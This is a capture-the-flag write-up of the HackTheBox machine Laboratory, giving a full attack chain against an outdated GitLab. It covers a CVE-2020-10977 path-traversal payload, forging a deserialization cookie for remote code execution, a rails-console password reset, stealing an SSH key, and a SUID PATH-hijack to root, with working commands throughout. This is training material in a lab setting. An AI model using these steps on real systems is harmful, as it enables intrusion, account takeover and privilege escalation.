<!-- Rebuilt from my notes; the exploitation steps were verified against public references. Flag values are left as placeholders to fill in from my own run. -->
# <div align="center">[Laboratory - HackTheBox writeup](https://app.hackthebox.com/machines/Laboratory)</div>

<div align="center">Leaking the Rails secret from an outdated GitLab to forge a cookie into remote code execution, resetting a user's password from the rails console to pull their SSH key out of a private repo, then hijacking PATH on a SUID helper that calls chmod without a full path to become root.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Laboratory" width="300" /></p>

## Introduction

**Laboratory** is an Easy Linux machine running a self-hosted **GitLab**. I started by pulling a virtual host out of the TLS certificate, found an outdated GitLab on it, and used **CVE-2020-10977** to read the Rails secret and turn it into remote code execution as `git`. From there I reset `dexter`'s password through the rails console, logged into GitLab as him, and recovered his SSH key from a private project. Finally I escalated to root by **PATH-hijacking** a SUID helper, `docker-security`, that calls `chmod` without an absolute path.

## Enumeration

I kicked off with a service scan.

```
nmap -sC -sV -oA nmap/laboratory 10.10.10.216
```

```
PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 8.2p1 Ubuntu
80/tcp  open  http     Apache httpd 2.4.41
|_http-title: Did not follow redirect to https://laboratory.htb/
443/tcp open  ssl/http Apache httpd 2.4.41
| ssl-cert: Subject: commonName=laboratory.htb
| Subject Alternative Name: DNS:git.laboratory.htb
```

Three ports. Port 80 redirects to `https://laboratory.htb/`, and the TLS certificate on 443 gives me a second name in its Subject Alternative Name: `git.laboratory.htb`. I added both to my hosts file.

```
echo '10.10.10.216 laboratory.htb git.laboratory.htb' | sudo tee -a /etc/hosts
```

The main site is a static corporate page with nothing useful. The interesting one is `git.laboratory.htb`, which serves a **GitLab** instance. Its version is printed in the page source and under `/help`.

```
GitLab Community Edition 12.8.1
```

That version is old enough to be worth a look.

## Foothold - GitLab file read to RCE

GitLab lets me register my own account. The signup filters email domains, but an address on the box's own domain is accepted.

```
anything@laboratory.htb
```

GitLab 12.8.1 is vulnerable to **CVE-2020-10977**, a path traversal in the issue-move feature that gives arbitrary file read. The idea is to create two projects, open an issue in the first whose description references a file by path traversal, and then move that issue to the second project, which triggers the read.

I first proved the read with a known file, then pointed it at the GitLab Rails secrets file.

```
![a](/uploads/11111111111111111111111111111111/../../../../../../../../../../../../../../opt/gitlab/embedded/service/gitlab-rails/config/secrets.yml)
```

Moving the issue to the second project attaches the file, and I pulled out the signing key.

```
cat secrets.yml | grep secret_key_base
```

```
secret_key_base: <leaked key>
```

That key is the whole game. GitLab signs the `experimentation_subject_id` cookie with `secret_key_base` and then **Marshal-deserializes** it, so with the key I can forge a cookie that deserializes straight into code execution. I rebuilt the matching GitLab locally to use its rails console, swapped in the leaked key, and generated a signed cookie wrapping an ERB payload.

```
docker run -it gitlab/gitlab-ce:12.8.1-ce.0
sed -i "s/secret_key_base: .*/secret_key_base: <leaked key>/g" /opt/gitlab/embedded/service/gitlab-rails/config/secrets.yml
gitlab-rails console
```

In the console I built the cookie: set the serializer to `:marshal`, wrapped an ERB reverse-shell payload in `ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy` (the gadget that fires on deserialization), signed it, and printed it. Then I sent it to the target with a listener waiting.

```
curl -k "https://git.laboratory.htb/users/sign_in" -b "experimentation_subject_id=<forged cookie>"
```

The whole chain is also wrapped up in the Metasploit module `exploit/multi/http/gitlab_file_read_rce`, which takes my registered credentials, leaks the key, and pops the shell in one go. Either way I land a shell.

```
id
uid=998(git) gid=998(git) groups=998(git)
```

## Lateral Movement - git to dexter

As `git` I have access to the GitLab rails console, which runs with full control over the application. The simplest route to a real user is to reset `dexter`'s web password, then log in as him.

```
gitlab-rails console
```

```ruby
user = User.find_by_username 'dexter'
user.password = 'Password@123'
user.password_confirmation = 'Password@123'
user.save!
```

I logged into the GitLab web UI as `dexter` with that password. He owns a private project, **SecureDocker**, and inside it is his SSH private key at `dexter/.ssh/id_rsa`. I cloned the repo, fixed the key's permissions, and used it to SSH in.

```
chmod 600 id_rsa
ssh -i id_rsa dexter@laboratory.htb
```

```
dexter@laboratory:~$ cat user.txt
<user flag>
```

## Privilege Escalation - SUID PATH hijack

I looked for SUID binaries owned by root and one stood out that is not a standard system file.

```
find / -user root -perm -4000 -exec ls -alh {} \; 2>/dev/null | grep -v snap
```

```
-rwsr-xr-x 1 root dexter /usr/local/bin/docker-security
```

Running it does nothing visible, so I checked what it actually calls. The binary sets its UID and GID to 0 and then runs a couple of `chmod` commands through `system()`, but it calls `chmod` by name with no absolute path.

```
strings /usr/local/bin/docker-security
```

```
chmod 700 /usr/bin/docker
chmod 660 /var/run/docker.sock
```

Because `chmod` is resolved through `$PATH`, I can drop my own `chmod` earlier in the path and have the SUID binary run it as root. I pointed it at a shell.

```
echo '/bin/bash' > /tmp/chmod
chmod 777 /tmp/chmod
export PATH=/tmp:$PATH
/usr/local/bin/docker-security
```

The binary runs my fake `chmod` as root and drops me into a root shell.

```
# id
uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
<root flag>
```

Rooted.
